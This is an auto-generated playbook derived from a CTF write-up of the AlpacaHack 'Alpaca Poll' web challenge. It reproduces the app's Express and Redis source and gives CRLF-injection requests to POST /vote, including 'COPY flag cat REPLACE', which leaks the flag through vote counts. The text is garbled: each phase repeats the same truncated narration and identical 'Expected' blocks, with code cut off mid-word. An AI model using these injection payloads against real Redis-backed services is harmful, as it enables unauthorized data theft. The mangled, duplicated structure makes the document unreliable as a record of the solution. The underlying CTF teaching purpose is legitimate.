# Alpaca Poll

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-1248B9EACF67EEC6`
> Repository: siunam321/CTF-Writeups
> Original path: AlpacaHack-Round-7-Web/Alpaca-Poll/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/AlpacaHack-Round-7-Web/Alpaca-Poll/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

42 solves / 146 points Author: @st98 Overall difficulty for me (From 1-10 stars): ★★☆☆☆☆☆☆☆☆

## Concept

42 solves / 146 points Author: @st98 Overall difficulty for me (From 1-10 stars): ★★☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Alpaca Poll and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Enumeration (command 2)
- Enumeration (command 3)
- Exploitation

## Tools

burpsuite, python, file, docker

## Phases

### enumeration: Enumeration

Index page: In here, we can vote for our favorite animal. Let's try that! Burp Suite HTTP history: When we click one of those animals, it'll send a POST request to /vote with parameter animal. To have a better understanding in this web application, we should read its source code! In this challenge, we can download a file: After reading the source code a little bit, we can know that: 1. This web application is written in JavaScript with Express.js framework 2. The DBMS (Database Management System

```bash
┌[siunam♥Mercury]-(~/ctf/AlpacaHack-Round-7-(Web)/Alpaca-Poll)-[2024.12.01|13:52:22(HKT)]
└> file alpaca-poll.tar.gz
alpaca-poll.tar.gz: gzip compressed data, from Unix, original size modulo 2^32 163840
┌[siunam♥Mercury]-(~/ctf/AlpacaHack-Round-7-(Web)/Alpaca-Poll)-[2024.12.01|13:52:24(HKT)]
└> tar xvzf alpaca-poll.tar.gz
alpaca-poll/
alpaca-poll/compose.yaml
alpaca-poll/web/
alpaca-poll/web/index.js
alpaca-poll/web/package.json
alpaca-poll/web/package-lock.json
alpaca-poll/web/Dockerfile
alpaca-poll/web/static/
alpaca-poll/web/static/style.css
alpaca-poll/web/static/index.html
alpaca-poll/web/static/alpaca.svg
alpaca-poll/web/redis.conf
alpaca-poll/web/.dockerignore
alpaca-poll/web/db.js
alpaca-poll/web/start.sh
```

**Expected:** import { init, vote, getVotes } from './db.js';
[...]
const FLAG = process.env.FLAG || '<REDACTED_FLAG>';
[...]
await init(FLAG); // initialize Redis
...
import net from 'node:net';

function connect() {
    return new Promise(resolve => {
        const socket = net.connect('6379', 'localhost', () => {
            resolve(socket);
        });
    });
}

function send(socket, data) {
    console.info('[send]', JSON.stringify(data));
    socket.write(data);

    return new Promise(resolve => {
        socket.on('data', data => {
            console.info('[recv]', JSON.stringify(data.toString()));
            resolve(data.toString());
        })
    });
}

const ANIMALS = ['dog', 'cat', 'alpaca'];
[...]
export async function init(flag) {
    const socket = await connect();

    let message = '';
    for (const animal of ANIMALS) {
        const votes = animal === 'alpaca' ? 10000 : Math.random() * 100 | 0;
        message += `SET ${animal} ${votes}\r\n`;
    }

    message += `SET flag ${flag}\r\n`; // please exfiltrate this

    await send(socket, message);
    socket.destroy();
}
...
import { init, vote, getVotes } from './db.js';
[...]
app.get('/votes', async (req, res) => {
    re

### enumeration: Enumeration (command 2)

Index page: In here, we can vote for our favorite animal. Let's try that! Burp Suite HTTP history: When we click one of those animals, it'll send a POST request to /vote with parameter animal. To have a better understanding in this web application, we should read its source code! In this challenge, we can download a file: After reading the source code a little bit, we can know that: 1. This web application is written in JavaScript with Express.js framework 2. The DBMS (Database Management System

```javascript
const ANIMALS = ['dog', 'cat', 'alpaca'];
export async function getVotes() {
    const socket = await connect();

    let message = '';
    for (const animal of ANIMALS) {
        message += `GET ${animal}\r\n`;
    }

    const reply = await send(socket, message);
    socket.destroy();

    let result = {};
    for (const [index, match] of Object.entries([...reply.matchAll(/\$\d+\r\n(\d+)/g)])) {
        result[ANIMALS[index]] = parseInt(match[1], 10);
    }

    return result;
}
```

**Expected:** import { init, vote, getVotes } from './db.js';
[...]
const FLAG = process.env.FLAG || '<REDACTED_FLAG>';
[...]
await init(FLAG); // initialize Redis
...
import net from 'node:net';

function connect() {
    return new Promise(resolve => {
        const socket = net.connect('6379', 'localhost', () => {
            resolve(socket);
        });
    });
}

function send(socket, data) {
    console.info('[send]', JSON.stringify(data));
    socket.write(data);

    return new Promise(resolve => {
        socket.on('data', data => {
            console.info('[recv]', JSON.stringify(data.toString()));
            resolve(data.toString());
        })
    });
}

const ANIMALS = ['dog', 'cat', 'alpaca'];
[...]
export async function init(flag) {
    const socket = await connect();

    let message = '';
    for (const animal of ANIMALS) {
        const votes = animal === 'alpaca' ? 10000 : Math.random() * 100 | 0;
        message += `SET ${animal} ${votes}\r\n`;
    }

    message += `SET flag ${flag}\r\n`; // please exfiltrate this

    await send(socket, message);
    socket.destroy();
}
...
import { init, vote, getVotes } from './db.js';
[...]
app.get('/votes', async (req, res) => {
    re

### enumeration: Enumeration (command 3)

Index page: In here, we can vote for our favorite animal. Let's try that! Burp Suite HTTP history: When we click one of those animals, it'll send a POST request to /vote with parameter animal. To have a better understanding in this web application, we should read its source code! In this challenge, we can download a file: After reading the source code a little bit, we can know that: 1. This web application is written in JavaScript with Express.js framework 2. The DBMS (Database Management System

Documented artifact:
GET dog
GET cat
GET alpaca

**Expected:** import { init, vote, getVotes } from './db.js';
[...]
const FLAG = process.env.FLAG || '<REDACTED_FLAG>';
[...]
await init(FLAG); // initialize Redis
...
import net from 'node:net';

function connect() {
    return new Promise(resolve => {
        const socket = net.connect('6379', 'localhost', () => {
            resolve(socket);
        });
    });
}

function send(socket, data) {
    console.info('[send]', JSON.stringify(data));
    socket.write(data);

    return new Promise(resolve => {
        socket.on('data', data => {
            console.info('[recv]', JSON.stringify(data.toString()));
            resolve(data.toString());
        })
    });
}

const ANIMALS = ['dog', 'cat', 'alpaca'];
[...]
export async function init(flag) {
    const socket = await connect();

    let message = '';
    for (const animal of ANIMALS) {
        const votes = animal === 'alpaca' ? 10000 : Math.random() * 100 | 0;
        message += `SET ${animal} ${votes}\r\n`;
    }

    message += `SET flag ${flag}\r\n`; // please exfiltrate this

    await send(socket, message);
    socket.destroy();
}
...
import { init, vote, getVotes } from './db.js';
[...]
app.get('/votes', async (req, res) => {
    re

### exploitation: Exploitation

Armed with the above information, POST route /vote is vulnerable to CRLF injection. To confirm it, we can setup a local testing environment via Docker: And send the following POST request: Note: %0d%0a is URL encoded CRLF character. Log messages: Yep! We totally injected our own Redis command! Hmm... But how should we exfiltrate the key flag? Maybe we could copy the key flag and overwrite the animal key, such as dog, cat? According to the Redis commands documentation, we can use the COPY command

Documented artifact:
POST /vote HTTP/1.1
Host: localhost:3000
Content-Type: application/x-www-form-urlencoded
Content-Length: 28

animal=dog%0d%0a%0d%0afoobar

**Expected:** ┌[siunam♥Mercury]-(~/ctf/AlpacaHack-Round-7-(Web)/Alpaca-Poll)-[2024.12.01|14:20:54(HKT)]
└> cd alpaca-poll  
┌[siunam♥Mercury]-(~/ctf/AlpacaHack-Round-7-(Web)/Alpaca-Poll/alpaca-poll)-[2024.12.01|14:20:57(HKT)]
└> docker compose up --build
[...]
Attaching to alpaca-poll-1
alpaca-poll-1  | [send] "SET dog 2\r\nSET cat 76\r\nSET alpaca 10000\r\nSET flag <REDACTED_FLAG>\r\n"
alpaca-poll-1  | [recv] "+OK\r\n+OK\r\n+OK\r\n+OK\r\n"
alpaca-poll-1  | server listening on 3000
...
{"dog":6,"cat":10000}
...
#!/bin/bash
redis-server ./redis.conf &
[...]
...
###############################################################################
# I added L1082-1112 to disable dangerous commands and changed some configs to change directories used by Redis.
# Nothing else has been changed from the default config installed with `apt install -y redis`.
###############################################################################
[...]
# disable @dangerous commands
rename-command flushdb ""
rename-command acl ""
rename-command slowlog ""
rename-command debug ""
rename-command role ""
[...]
...
{"dog":6,"cat":65,"alpaca":10000}
...
┌[siunam♥Mercury]-(~/ctf/AlpacaHack-Round-7-(Web)/Alpaca-Poll)-[2024.12.0

### exploitation: Exploitation (command 2)

Armed with the above information, POST route /vote is vulnerable to CRLF injection. To confirm it, we can setup a local testing environment via Docker: And send the following POST request: Note: %0d%0a is URL encoded CRLF character. Log messages: Yep! We totally injected our own Redis command! Hmm... But how should we exfiltrate the key flag? Maybe we could copy the key flag and overwrite the animal key, such as dog, cat? According to the Redis commands documentation, we can use the COPY command

```bash
alpaca-poll-1  | [send] "INCR dog\r\nfoobar\r\n"
alpaca-poll-1  | [recv] ":5\r\n-ERR unknown command 'foobar', with args beginning with: \r\n"
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/AlpacaHack-Round-7-(Web)/Alpaca-Poll)-[2024.12.01|14:20:54(HKT)]
└> cd alpaca-poll  
┌[siunam♥Mercury]-(~/ctf/AlpacaHack-Round-7-(Web)/Alpaca-Poll/alpaca-poll)-[2024.12.01|14:20:57(HKT)]
└> docker compose up --build
[...]
Attaching to alpaca-poll-1
alpaca-poll-1  | [send] "SET dog 2\r\nSET cat 76\r\nSET alpaca 10000\r\nSET flag <REDACTED_FLAG>\r\n"
alpaca-poll-1  | [recv] "+OK\r\n+OK\r\n+OK\r\n+OK\r\n"
alpaca-poll-1  | server listening on 3000
...
{"dog":6,"cat":10000}
...
#!/bin/bash
redis-server ./redis.conf &
[...]
...
###############################################################################
# I added L1082-1112 to disable dangerous commands and changed some configs to change directories used by Redis.
# Nothing else has been changed from the default config installed with `apt install -y redis`.
###############################################################################
[...]
# disable @dangerous commands
rename-command flushdb ""
rename-command acl ""
rename-command slowlog ""
rename-command debug ""
rename-command role ""
[...]
...
{"dog":6,"cat":65,"alpaca":10000}
...
┌[siunam♥Mercury]-(~/ctf/AlpacaHack-Round-7-(Web)/Alpaca-Poll)-[2024.12.0

### exploitation: Exploitation (command 3)

Armed with the above information, POST route /vote is vulnerable to CRLF injection. To confirm it, we can setup a local testing environment via Docker: And send the following POST request: Note: %0d%0a is URL encoded CRLF character. Log messages: Yep! We totally injected our own Redis command! Hmm... But how should we exfiltrate the key flag? Maybe we could copy the key flag and overwrite the animal key, such as dog, cat? According to the Redis commands documentation, we can use the COPY command

Documented artifact:
POST /vote HTTP/1.1
Host: localhost:3000
Content-Type: application/x-www-form-urlencoded
Content-Length: 43

animal=dog%0d%0a%0d%0aCOPY+flag+cat+REPLACE

**Expected:** ┌[siunam♥Mercury]-(~/ctf/AlpacaHack-Round-7-(Web)/Alpaca-Poll)-[2024.12.01|14:20:54(HKT)]
└> cd alpaca-poll  
┌[siunam♥Mercury]-(~/ctf/AlpacaHack-Round-7-(Web)/Alpaca-Poll/alpaca-poll)-[2024.12.01|14:20:57(HKT)]
└> docker compose up --build
[...]
Attaching to alpaca-poll-1
alpaca-poll-1  | [send] "SET dog 2\r\nSET cat 76\r\nSET alpaca 10000\r\nSET flag <REDACTED_FLAG>\r\n"
alpaca-poll-1  | [recv] "+OK\r\n+OK\r\n+OK\r\n+OK\r\n"
alpaca-poll-1  | server listening on 3000
...
{"dog":6,"cat":10000}
...
#!/bin/bash
redis-server ./redis.conf &
[...]
...
###############################################################################
# I added L1082-1112 to disable dangerous commands and changed some configs to change directories used by Redis.
# Nothing else has been changed from the default config installed with `apt install -y redis`.
###############################################################################
[...]
# disable @dangerous commands
rename-command flushdb ""
rename-command acl ""
rename-command slowlog ""
rename-command debug ""
rename-command role ""
[...]
...
{"dog":6,"cat":65,"alpaca":10000}
...
┌[siunam♥Mercury]-(~/ctf/AlpacaHack-Round-7-(Web)/Alpaca-Poll)-[2024.12.0

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `AlpacaHack-Round-7-Web/Alpaca-Poll/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/AlpacaHack-Round-7-Web/Alpaca-Poll/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
